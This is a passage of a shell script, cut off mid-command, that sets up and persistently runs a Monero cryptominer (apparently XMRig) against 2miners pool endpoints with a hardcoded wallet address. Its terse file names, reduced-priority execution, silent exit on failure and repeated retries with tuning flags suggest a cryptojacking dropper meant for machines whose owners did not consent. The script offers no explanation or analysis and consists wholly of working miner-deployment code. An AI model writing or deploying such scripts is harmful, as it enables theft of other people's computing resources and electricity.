
echo "xmr.2miners.com 2222 " >> p.txt
echo "xmr.2miners.com 12222 --tls" >> p.txt
cat > s.sh <<'EOS'
#!/bin/sh
D=$(cd "$(dirname "$0")" && pwd)
X="$D/x"
[ -s "$D/ld.txt" ] && X="$(cat "$D/ld.txt") $D/x"
$X --version >/dev/null 2>&1 || exit 7
HG=0
command -v grep >/dev/null 2>&1 && HG=1
NI=""
command -v nice >/dev/null 2>&1 && NI="nice -n 10"
hit() { [ "$HG" = 1 ] && grep -qaE "$1" "$D/m.log" 2>/dev/null; }
while :; do
 set -- $(cat "$D/p.txt")
 while [ $# -ge 3 ]; do
  H=$1; P=$2; F=$3; shift 3
  [ -n "$P" ] || continue
  T=0
  while [ "$T" -lt 4 ]; do
   case "$T" in
     0) E="--cpu-max-threads-hint 60" ;;
     1) E="--no-huge-pages" ;;
     2) E="--huge-pages-jit --no-huge-pages" ;;
     *) E="" ;;
   esac
   : > "$D/m.log"
   $NI $X --donate-level 1 -o "$H:$P" -u 48LcctreDeV7LSrgnEydz2fAg1h5Act2eXnpuHS7fZxuaFfX535q5CkUhSKoDbFo9HEWfx88SHpCLZ6wDkgxE5Y2BXAMRRn -p d21 -k --no-color --re